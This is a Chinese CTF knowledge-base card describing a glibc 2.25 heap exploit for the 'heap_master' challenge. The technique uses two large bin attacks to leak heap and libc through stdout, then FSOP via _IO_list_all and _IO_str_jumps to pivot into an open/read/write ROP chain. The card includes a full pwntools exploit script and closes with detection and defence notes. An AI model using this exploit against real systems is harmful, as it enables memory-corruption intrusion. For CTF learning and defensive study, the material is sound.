---
id: binary-pwn-heap-glibc225-double-largebin-stdout-leak-io-list-all-strjumps-orw
title: glibc 2.25 两次 large bin attack：改 _IO_2_1_stdout_ 泄堆与 libc，再改 _IO_list_all 经 _IO_str_jumps 伪造 FILE 栈迁移到 mmap ROP 做 ORW
type: scenario
domain: binary
path: binary/pwn/heap
technique: double-largebin-stdout-leak-io-list-all-io-str-jumps-stack-pivot-orw
tags:
- pwn
- heap
- largebin-attack
- glibc-2.25
- stdout-leak
- io-list-all
- io-str-jumps
- fsop
- stack-pivot
- orw
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1331
  verified_at: '2026-12-16T20:05:46+08:00'
  notes: 已对照原文 heap_master 脚本核对：两次 large bin attack（p16(stdout-0x10)/p16(stdout) 与 _IO_list_all-0x10/-0x20）、0x83c0/0x39e5f0 泄露偏移、_IO_str_jumps=0x39A500、gadget 0x1feea/0xf9619/0x3870/0x1fd94/0x10fa54、fake_IO_strfile 与 ORW 链均与原文一致；dedup 判 append_scenario（top likely_duplicate 为 glibc 2.35 wide-FILE/setcontext 版）：libc 版本、泄露原语、vtable 家族与栈迁移 gadget 均不同，判不同链并列保留；原文为题目 libc 环境非版本声明，未设 affected_versions；未复跑。
url: /docs/binary/pwn/heap/binary-pwn-heap-glibc225-double-largebin-stdout-leak-io-list-all-strjumps-orw/
draft: false
kb_aliases:
- heap_master
- 两次 large bin attack
- large bin attack stdout 泄露
- large bin attack _IO_list_all
- _IO_str_jumps FSOP 栈迁移
- glibc 2.25 FSOP ORW
---

## 一句话结论

一道 64 位 glibc 2.25 堆题（按 offset 操作的一块大内存，远程无 `/bin` 只能程序内 ORW）：用两次 large bin attack——第一次把 victim 的 bk/bk_nextsize 部分覆写到 `_IO_2_1_stdout_`，大块插入时把堆指针写进 stdout 结构，下一次输出即泄露 heap 与 libc；第二次同样把 bk/bk_nextsize 指到 `_IO_list_all`，把堆上的伪造 FILE 挂进 `_IO_list_all`，退出时经 `_IO_str_jumps` 得到一次任意函数调用，把栈迁移到该 mmap 区事先布置好的 ROP 链，用 libc 的 open/read/write（ORW）读出 flag。

## 原理

- **large bin attack 写原语**：向 large bin 插入 chunk 时，如果 victim 的 `bk_nextsize`/`bk` 可控，插入逻辑会把 victim（堆地址）写到 `bk_nextsize->fd_nextsize`（偏移 +0x20）和 `bk->fd`（偏移 +0x10）等位置——等价于“向任意地址写一个受控的堆地址”。在 2.25 上除原有校验外，可借低 2 字节 `p16()` 部分覆写减少 ASLR 需求（原文用 `guess`（0x40）4 bit 爆破低地址）。
- **第一次 large bin attack → stdout 泄露**：把 victim 的 bk / bk_nextsize 部分覆写为 `_IO_2_1_stdout_-0x10` / `_IO_2_1_stdout_`（原文 `p16(stdout-0x10)`、`p16(stdout)`，`stdout=((guess|6)<<8)`），接着 free 另一块触发 large bin 插入：堆指针写进 `_IO_2_1_stdout_` 的字段后，程序下一次菜单输出会把该处当作字符串/缓冲写出，从而泄露：
  `heap = u64(p.recv(8)) - 0x83c0`、`libc.address = u64(p.recv(8)) - 0x39e5f0`（偏移按目标 libc）。
- **第二次 large bin attack → `_IO_list_all`**：构造 victim 的 bk = `_IO_list_all-0x10`、bk_nextsize = `_IO_list_all-0x20`（`p64(libc.sym['_IO_list_all']-0x10)`、`...-0x20`），插入后把堆上伪造 FILE 的地址写进 `_IO_list_all`。
- **FSOP + `_IO_str_jumps`**：`exit()`/abort 时 `_IO_flush_all_lockp` 遍历 `_IO_list_all` 并对每个 FILE 走 vtable。伪造 FILE 的 vtable 用 2.25 段内合法跳表 `_IO_str_jumps`（原文 `libc.address+0x39A500`），让 flush 路径经 `_IO_str_*` 的字段间接调用到受控地址；原文在伪造 `_IO_strfile` 里放 `p64(p_rsp_r)`（`pop rsp; ret`）、`p64(heap+8)`、`p64(p_rsp_r13_r)`（`pop rsp; pop r13; ret`），并在 `+0xE0` 放 `p64(pp_j)`（`pop rbx; pop rbp; jmp rcx`，0x10fa54）——获得一次任意地址 call 后把栈迁到程序可编辑的 mmap/堆区。
- **ORW ROP 链**：远程没有 `/bin` 目录，不能靠 `system("/bin/sh")`。原文在 offset 0 起布置 `./flag\0\0` + ROP：`pop rdi; ret`（0x1feea）→ open(heap,0)；`pop rdx; pop rsi; ret`（0xf9619）设 0x100、heap+0x1337 → read(3, heap+0x1337, 0x100)；再 write(1, heap+0x1337, 0x100) 输出 flag。

## 触发条件

- 64 位 glibc 2.25 的堆菜单/偏移操作型题目：提供可反复 `add(size)`、`edit(offset, data)`、`free(offset)` 的大块可编辑区域（原文是在一块大的 mmap/堆区按偏移操作，编辑后还能继续操作）。
- 存在 large bin（chunk 可进入 large bin 且插入时 victim 的 bk/bk_nextsize 可控：来自可重复 edit 被释放 chunk 的数据 / 申请释放大小可控）。
- 能通过 stdout 输出泄露（程序有菜单回显或 printf）且能按低 2 字节部分覆写 guess 4 bit 命中 `_IO_2_1_stdout_`。
- 有与目标相同的 libc 文件以取 `_IO_list_all`、`_IO_str_*`、open/read/write 和 gadgets 偏移；远程环境无 `/bin/sh` 时用 ORW。
- 程序可触发 `exit()`/abort（原文在最后 `sendlineafter('>> ', '0')` 选退出）。

## 利用步骤

1. 逆向后确认菜单字段（`>>` / `size:` / `offset:` / `content:`）、可编辑区域基址与操作偏移、large bin 插入的 chunk size。
2. **第一次 large bin attack 泄 libc/堆**：按原文在 `offset=0x8800-0x7A0` 处用 `edit` 摆好 p1/p2/p3 的 size（0x331/0x411 等），`free` 后 `add(0x90)` 整理 large bin；再把 p2 的 bk/bk_nextsize 低 2 字节覆写为 `stdout-0x10`/`stdout`（`guess` 0x40 爆破），`free(p3)` 触发插入，`add(0x90)` 后读取输出：
   `heap = u64(p.recv(8)) - 0x83c0`；`libc.address = u64(p.recv(8)) - 0x39e5f0`。
3. **第二次 large bin attack 改 `_IO_list_all`**：`offset=0x100` 处类似摆 chunk（0x511 等），把 bk/bk_nextsize 写成 `_IO_list_all-0x10`/`_IO_list_all-0x20`，`free(p3)` 触发插入，`add(0x200)`。
4. **布置伪造 FILE 与 ROP**：`edit(0, './flag\x00\x00' + flat(orw))`；在伪造 FILE 处填写 `fake_IO_strfile = p64(0)+p64(pop_rsp_ret)+p64(heap+8)+p64(0)+p64(0)+p64(pop_rsp_r13_ret)`，`+0xD8` 写 `_IO_str_jumps`，`+0xE0` 写 `pop rbx;pop rbp;jmp rcx` gadget。
5. 选择退出（`0`）触发 `_IO_flush_all_lockp` → 经 `_IO_list_all` 的假 FILE 与 `_IO_str_jumps` 跳去 `pop rsp; ret` → 栈迁移到 `heap+8` 的 ROP → open(`./flag`)/read/write 吐出 flag。

## PoC

```python
from pwn import *
context.update(os='linux', arch='amd64')
libc = ELF('./lib/libc.so.6')
def g(off): return libc.address + off

def _add(p, size):
    p.sendlineafter('>> ', '1'); p.sendlineafter('size: ', str(size))
def _edit(p, off, cont):
    p.sendlineafter('>> ', '2'); p.sendlineafter('offset: ', str(off))
    p.sendlineafter('size: ', str(len(cont))); p.sendafter('content: ', cont)
def _del(p, off):
    p.sendlineafter('>> ', '3'); p.sendlineafter('offset: ', str(off))

def exploit(p, guess=0x40):
    stdout = (guess | 6) << 8
    # ---------- 1) large bin attack -> _IO_2_1_stdout_ 泄露 heap/libc
    offset = 0x8800 - 0x7A0
    _edit(p, offset+8, p64(0x331)); _edit(p, offset+8+0x330, p64(0x31))
    _edit(p, offset+8+0x360, p64(0x411)); _edit(p, offset+8+0x360+0x410, p64(0x31))
    _edit(p, offset+8+0x360+0x440, p64(0x411)); _edit(p, offset+8+0x360+0x440+0x410, p64(0x31))
    _edit(p, offset+8+0x360+0x440+0x440, p64(0x31))
    _del(p, offset+0x10); _del(p, offset+0x10+0x360); _add(p, 0x90)
    _edit(p, offset+8+0x360, p64(0x101)*3)
    _edit(p, offset+8+0x460, p64(0x101)*3)
    _edit(p, offset+8+0x560, p64(0x101)*3)
    _del(p, offset+0x10+0x370); _add(p, 0x90)
    _del(p, offset+0x10+0x360); _add(p, 0x90)
    _edit(p, offset+8+0x360, p64(0x3f1) + p64(0) + p16(stdout-0x10))   # bk
    _edit(p, offset+8+0x360+0x18, p64(0) + p16(stdout))                # bk_nextsize
    _del(p, offset+0x10+0x360+0x440); _add(p, 0x90)
    p.recv(0x10)
    heap = u64(p.recv(8)) - 0x83c0
    libc.address = u64(p.recv(8)) - 0x39e5f0

    # ---------- 2) 第二次 large bin attack -> _IO_list_all
    offset = 0x100
    _edit(p, offset+8, p64(0x331)); _edit(p, offset+8+0x330, p64(0x31))
    _edit(p, offset+8+0x360, p64(0x511)); _edit(p, offset+8+0x360+0x510, p64(0x31))
    _edit(p, offset+8+0x360+0x540, p64(0x511)); _edit(p, offset+8+0x360+0x540+0x510, p64(0x31))
    _edit(p, offset+8+0x360+0x540+0x540, p64(0x31))
    _del(p, offset+0x10); _del(p, offset+0x10+0x360); _add(p, 0x90)
    _edit(p, offset+8+0x360, p64(0x4f1) + p64(0)
          + p64(libc.sym['_IO_list_all']-0x10) + p64(0) + p64(libc.sym['_IO_list_all']-0x20))
    _del(p, offset+0x10+0x360+0x540); _add(p, 0x200)

    # ---------- 3) fake FILE + _IO_str_jumps -> 任意 call -> 栈迁移 -> ORW
    p_rdi_r     = g(0x1feea)  # pop rdi ; ret
    p_rdx_rsi_r = g(0xf9619)  # pop rdx ; pop rsi ; ret
    p_rsp_r     = g(0x3870)   # pop rsp ; ret
    p_rsp_r13_r = g(0x1fd94)  # pop rsp ; pop r13 ; ret
    pp_j        = g(0x10fa54) # pop rbx ; pop rbp ; jmp rcx

    orw = [p_rdi_r, heap, p_rdx_rsi_r, 0, 0, libc.sym['open'],
           p_rdi_r, 3, p_rdx_rsi_r, 0x100, heap+0x1337, libc.sym['read'],
           p_rdi_r, 1, p_rdx_rsi_r, 0x100, heap+0x1337, libc.sym['write']]
    fake_IO_strfile = p64(0) + p64(p_rsp_r) + p64(heap+8) + p64(0) + p64(0) + p64(p_rsp_r13_r)

    _edit(p, 0, b'./flag\x00\x00' + flat(orw))
    _edit(p, offset+0x360+0x540, fake_IO_strfile)
    _edit(p, offset+0x360+0x540+0xD8, p64(libc.address + 0x39A500))   # _IO_str_jumps
    _edit(p, offset+0x360+0x540+0xE0, p64(pp_j))

    p.sendlineafter('>> ', '0')   # 退出 -> _IO_flush_all_lockp -> FSOP -> ROP
    p.interactive()
```

注：PoC 按原文脚本整理（只保留关键流程与常量）；`0x39A500`（`_IO_str_jumps`）、`0x39e5f0`、gadgets 偏移及 `guess` 依赖目标 libc/版本与 4bit 爆破；未在本机复跑。

## 变体与关联

- 变体（large bin attack → FSOP）：[[binary-pwn-heap-largebin-io-list-all-wide-file-setcontext-orw]]（2.35 wide FILE 版）；同用 `_IO_str_jumps` 的 FSOP：[[binary-pwn-heap-io-str-jumps-finish-free-buffer-system]]、[[binary-pwn-heap-fsop-io-wstr-jumps-double-chain-index]]、[[binary-pwn-heap-house-of-orange-topchunk-fsop-io-list-all-system]]、[[binary-pwn-heap-house-of-orange-unsortedbin-io-list-all-fsop-system]]。
- 变体（无 show 的 stdout 泄露）：[[binary-pwn-heap-largebin-stdout-flags-heap-addr-writebase-nullbyte-leak]]（largebin 改 `_IO_2_1_stdout_._flags`/`_IO_write_base` 泄漏）、[[binary-pwn-heap-largebin-attack-mp-tcache-bins-stack-rop]]。
- 关联（其它写到 stdout 的堆泄露原语）：[[binary-pwn-heap-global-max-fast-fastbinsy-oob-heap-addr-write-stdout-leak-free-hook]]（该卡 notes 也以 heap_master 为案例讨论 unsorted/fastbin 改 stdout 字段）。
- 边界：glibc 2.27+ 对 large bin 插入增加了 `bck->fd == victim` 等校验（需用相应版本的绕过，如 largebin attack 中间插入校验）；`_IO_vtable_check`（2.24+）要求 vtable 必须在合法段（故只能用 `_IO_str_jumps` 等段内跳表，不能直接写堆上假 vtable）；没有 stdout 输出或没有 `exit` 触发 flush/abort 时需换触发点；无 libc 文件则需先泄 libc 后识别版本。

## 检测与防御

- 检测：堆题中可反复 edit 已释放大块、large bin 相关 size 反复申请/释放且带 `p16` 低字节部分覆写的交互流量；程序对已释放 chunk 的可编辑内容无校验；glibc 2.25 老版本二进制/容器（可升级 glibc 2.27+ 大型插入校验与 2.35 后的加固）；监控 `_IO_list_all`/`_IO_2_1_stdout_` 附近异常指针改写（需 ptrace/内存保护）。
- 防御：升级 glibc；启用 full RELRO/PIE/ASLR/NX；`free` 后清空指针与校验 size；禁止对已释放 chunk 再 edit（UAF 防护）；对用户输入的 size 做白名单/上限；避免在高价值进程里使用过老的 glibc，或使用 hardened allocator（scudo/hardened_malloc）。
